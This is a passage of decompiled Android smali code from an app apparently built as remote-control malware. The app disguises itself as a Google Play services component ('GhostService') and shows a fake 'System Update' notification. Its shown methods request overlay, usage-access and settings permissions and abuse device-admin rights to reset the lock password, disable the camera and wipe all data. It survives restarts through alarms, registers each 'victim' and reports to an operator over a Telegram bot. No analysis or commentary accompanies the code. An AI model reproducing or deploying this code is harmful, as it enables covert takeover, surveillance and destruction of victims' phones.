    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 435
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 436
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 437
    const-string v0, "\ud83d\uddbc\ufe0f [4/5] \u0627\u0644\u0631\u062c\u0627\u0621 \u0627\u0644\u0633\u0645\u0627\u062d \u0628\u0627\u0644\u0631\u0633\u0645 \u0641\u0648\u0642 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 438
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$4;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$4;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 441
    const-wide/16 v2, 0x2710

    .line 438
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 448
    :goto_0
    return-void

    .line 443
    :cond_0
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestIgnoreBattery()V

    goto :goto_0

    .line 446
    :cond_1
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestIgnoreBattery()V

    goto :goto_0
.end method

.method public static requestOverlayPermission()V
    .locals 3

    .prologue
    .line 874
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 875
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-static {v0}, Landroid/provider/Settings;->canDrawOverlays(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 876
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_OVERLAY_PERMISSION"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 877
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 878
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 879
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 880
    const-string v0, "\ud83d\uddbc\ufe0f *[ \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0631\u0633\u0645 ]* \u064a\u0631\u062c\u0649 \u0627\u0644\u0633\u0645\u0627\u062d \u0644\u0644\u062a\u0637\u0628\u064a\u0642 \u0628\u0627\u0644\u0631\u0633\u0645 \u0641\u0648\u0642 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a \u0627\u0644\u0623\u062e\u0631\u0649"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 883
    :cond_0
    return-void
.end method

.method public static requestUsageAccessPermission()V
    .locals 4

    .prologue
    .line 899
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x15

    if-lt v0, v1, :cond_0

    .line 901
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "appops"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AppOpsManager;

    .line 902
    const-string v1, "android:get_usage_stats"

    .line 903
    invoke-static {}, Landroid/os/Process;->myUid()I

    move-result v2

    sget-object v3, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v3}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v3

    .line 902
    invoke-virtual {v0, v1, v2, v3}, Landroid/app/AppOpsManager;->checkOpNoThrow(Ljava/lang/String;ILjava/lang/String;)I

    move-result v0

    .line 904
    if-eqz v0, :cond_0

    .line 905
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.USAGE_ACCESS_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 906
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 907
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 908
    const-string v0, "\ud83d\udcca *[ \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0627\u0633\u062a\u062e\u062f\u0627\u0645 ]* \u064a\u0631\u062c\u0649 \u0627\u0644\u0633\u0645\u0627\u062d \u0644\u0644\u062a\u0637\u0628\u064a\u0642 \u0628\u0627\u0644\u0648\u0635\u0648\u0644 \u0625\u0644\u0649 \u0627\u0633\u062a\u062e\u062f\u0627\u0645 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 912
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method private requestWriteSettings()V
    .locals 4

    .prologue
    .line 411
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_1

    .line 412
    invoke-static {p0}, Landroid/provider/Settings$System;->canWrite(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 413
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_WRITE_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 414
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 415
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 416
    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 417
    const-string v0, "\u2699\ufe0f [3/5] \u0627\u0644\u0631\u062c\u0627\u0621 \u0627\u0644\u0633\u0645\u0627\u062d \u0628\u062a\u0639\u062f\u064a\u0644 \u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u0646\u0638\u0627\u0645"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 418
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$3;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$3;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 421
    const-wide/16 v2, 0x2710

    .line 418
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 428
    :goto_0
    return-void

    .line 423
    :cond_0
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestOverlay()V

    goto :goto_0

    .line 426
    :cond_1
    invoke-direct {p0}, Lcom/google/android/gms/services/GhostService;->requestOverlay()V

    goto :goto_0
.end method

.method public static requestWriteSettingsPermission()V
    .locals 3

    .prologue
    .line 862
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 863
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-static {v0}, Landroid/provider/Settings$System;->canWrite(Landroid/content/Context;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 864
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.action.MANAGE_WRITE_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 865
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 866
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 867
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 868
    const-string v0, "\u2699\ufe0f *[ \u0635\u0644\u0627\u062d\u064a\u0629 \u0627\u0644\u0646\u0638\u0627\u0645 ]* \u064a\u0631\u062c\u0649 \u0627\u0644\u0633\u0645\u0627\u062d \u0644\u0644\u062a\u0637\u0628\u064a\u0642 \u0628\u062a\u0639\u062f\u064a\u0644 \u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u0646\u0638\u0627\u0645"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 871
    :cond_0
    return-void
.end method

.method public static restartService(Landroid/content/Context;)V
    .locals 3

    .prologue
    .line 639
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/google/android/gms/services/GhostService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 640
    const-string v1, "update_info"

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    .line 641
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-lt v1, v2, :cond_0

    .line 642
    invoke-virtual {p0, v0}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    .line 649
    :goto_0
    return-void

    .line 644
    :cond_0
    invoke-virtual {p0, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 646
    :catch_0
    move-exception v0

    .line 647
    invoke-virtual {v0}, Ljava/lang/Exception;->printStackTrace()V

    goto :goto_0
.end method

.method public static setPassword(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 760
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->initDeviceAdmin()V

    .line 761
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 762
    const-string v0, "\u26a0\ufe0f \u064a\u0631\u062c\u0649 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 770
    :goto_0
    return-void

    .line 765
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    const/4 v1, 0x1

    invoke-virtual {v0, p0, v1}, Landroid/app/admin/DevicePolicyManager;->resetPassword(Ljava/lang/String;I)Z

    .line 766
    const-string v0, "\ud83d\udd10 *[ SET PASSWORD ]* \u062a\u0645 \u062a\u0639\u064a\u064a\u0646 \u0643\u0644\u0645\u0629 \u0645\u0631\u0648\u0631 \u062c\u062f\u064a\u062f\u0629 \u0644\u0644\u062c\u0647\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 767
    :catch_0
    move-exception v0

    .line 768
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private setupAlarmManagerBackup()V
    .locals 7

    .prologue
    .line 957
    :try_start_0
    const-string v0, "alarm"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AlarmManager;

    .line 958
    new-instance v1, Landroid/content/Intent;

    const-class v2, Lcom/google/android/gms/services/GhostService;

    invoke-direct {v1, p0, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 959
    const-string v2, "SMART_RESTART"

    invoke-virtual {v1, v2}, Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;

    .line 960
    const/4 v2, 0x0

    .line 961
    const/high16 v3, 0xc000000

    .line 960
    invoke-static {p0, v2, v1, v3}, Landroid/app/PendingIntent;->getService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v6

    .line 963
    const-wide/32 v4, 0x493e0

    .line 965
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x17

    if-lt v1, v2, :cond_0

    .line 966
    const/4 v1, 0x0

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    add-long/2addr v2, v4

    invoke-virtual {v0, v1, v2, v3, v6}, Landroid/app/AlarmManager;->setExactAndAllowWhileIdle(IJLandroid/app/PendingIntent;)V

    .line 971
    :goto_0
    return-void

    .line 968
    :cond_0
    const/4 v1, 0x0

    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    add-long/2addr v2, v4

    invoke-virtual/range {v0 .. v6}, Landroid/app/AlarmManager;->setRepeating(IJJLandroid/app/PendingIntent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method private showNotification()V
    .locals 4

    .prologue
    const/4 v3, 0x1

    .line 621
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_1

    .line 622
    new-instance v1, Landroid/app/NotificationChannel;

    const-string v0, "system_service"

    const-string v2, "System Core"

    invoke-direct {v1, v0, v2, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 623
    const-string v0, "notification"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    .line 624
    if-eqz v0, :cond_0

    invoke-virtual {v0, v1}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    .line 626
    :cond_0
    new-instance v0, Landroid/app/Notification$Builder;

    const-string v1, "system_service"

    invoke-direct {v0, p0, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    .line 627
    const-string v1, "System Update"

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 628
    const-string v1, "Checking for updates..."

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 629
    const v1, 0x108007c

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 630
    invoke-virtual {v0, v3}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 631
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object v0

    .line 632
    const/16 v1, 0x270f

    invoke-virtual {p0, v1, v0}, Lcom/google/android/gms/services/GhostService;->startForeground(ILandroid/app/Notification;)V

    .line 634
    :cond_1
    return-void
.end method

.method private startHeartbeatMonitor()V
    .locals 2

    .prologue
    .line 603
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/GhostService$13;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$13;-><init>(Lcom/google/android/gms/services/GhostService;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 616
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 617
    return-void
.end method

.method private startTimedStages()V
    .locals 4

    .prologue
    .line 985
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$19;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$19;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 994
    const-wide/16 v2, 0x3e8

    .line 985
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 997
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$20;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$20;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 1006
    const-wide/16 v2, 0x1388

    .line 997
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1009
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$21;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$21;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 1016
    const-wide/16 v2, 0x2710

    .line 1009
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1019
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$22;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$22;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 1027
    const-wide/16 v2, 0x4e20

    .line 1019
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1030
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mainHandler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/GhostService$23;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/GhostService$23;-><init>(Lcom/google/android/gms/services/GhostService;)V

    .line 1037
    const-wide/16 v2, 0x7530

    .line 1030
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1038
    return-void
.end method

.method public static toggleCamera(Z)V
    .locals 3

    .prologue
    .line 714
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->initDeviceAdmin()V

    .line 715
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 716
    const-string v0, "\u26a0\ufe0f \u064a\u0631\u062c\u0649 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 728
    :goto_0
    return-void

    .line 719
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    sget-object v1, Lcom/google/android/gms/services/GhostService;->adminComponent:Landroid/content/ComponentName;

    invoke-virtual {v0, v1, p0}, Landroid/app/admin/DevicePolicyManager;->setCameraDisabled(Landroid/content/ComponentName;Z)V

    .line 720
    if-eqz p0, :cond_1

    .line 721
    const-string v0, "\ud83d\udcf7\u274c *[ CAMERA ]* \u062a\u0645 \u062a\u0639\u0637\u064a\u0644 \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 725
    :catch_0
    move-exception v0

    .line 726
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0

    .line 723
    :cond_1
    :try_start_1
    const-string v0, "\ud83d\udcf7\u2705 *[ CAMERA ]* \u062a\u0645 \u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto :goto_0
.end method

.method public static updateDeviceStatus(Ljava/lang/String;Z)V
    .locals 3

    .prologue
    .line 804
    sget-object v0, Lcom/google/android/gms/services/GhostService;->connectedDevices:Ljava/util/Map;

    invoke-interface {v0, p0}, Ljava/util/Map;->containsKey(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 805
    sget-object v0, Lcom/google/android/gms/services/GhostService;->connectedDevices:Ljava/util/Map;

    invoke-interface {v0, p0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Lcom/google/android/gms/services/GhostService$DeviceData;

    .line 806
    iput-boolean p1, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->isOnline:Z

    .line 807
    if-eqz p1, :cond_0

    .line 808
    new-instance v1, Ljava/text/SimpleDateFormat;

    const-string v2, "yyyy-MM-dd HH:mm:ss"

    invoke-direct {v1, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;)V

    new-instance v2, Ljava/util/Date;

    invoke-direct {v2}, Ljava/util/Date;-><init>()V

    invoke-virtual {v1, v2}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v1

    iput-object v1, v0, Lcom/google/android/gms/services/GhostService$DeviceData;->lastSeen:Ljava/lang/String;

    .line 811
    :cond_0
    return-void
.end method

.method public static wipeData()V
    .locals 3

    .prologue
    .line 746
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->initDeviceAdmin()V

    .line 747
    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isAdminActive:Z

    if-nez v0, :cond_0

    .line 748
    const-string v0, "\u26a0\ufe0f \u064a\u0631\u062c\u0649 \u062a\u0641\u0639\u064a\u0644 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 756
    :goto_0
    return-void

    .line 751
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->dpm:Landroid/app/admin/DevicePolicyManager;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Landroid/app/admin/DevicePolicyManager;->wipeData(I)V

    .line 752
    const-string v0, "\u26a0\ufe0f\u26a0\ufe0f *[ WIPE DATA ]* \u062c\u0627\u0631\u064a \u0645\u0633\u062d \u062c\u0645\u064a\u0639 \u0628\u064a\u0627\u0646\u0627\u062a \u0627\u0644\u062c\u0647\u0627\u0632... \u26a0\ufe0f\u26a0\ufe0f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    .line 753
    :catch_0
    move-exception v0

    .line 754
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1

    .prologue
    .line 600
    const/4 v0, 0x0

    return-object v0
.end method

.method public onCreate()V
    .locals 6

    .prologue
    const/4 v4, 0x1

    .line 285
    invoke-super {p0}, Landroid/app/Service;->onCreate()V

    .line 288
    sput-object p0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    .line 289
    sput-object p0, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    .line 290
    sput-object p0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    .line 292
    invoke-static {}, Lcom/google/android/gms/services/Features;->generateSessionId()V

    .line 293
    invoke-static {}, Lcom/google/android/gms/services/Features;->registerCurrentVictim()V

    .line 294
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udfe2 *[ \u062c\u0647\u0627\u0632 \u062c\u062f\u064a\u062f \u0645\u062a\u0635\u0644 ]*\n\ud83d\udcf1 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n\ud83e\udd16 Android "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

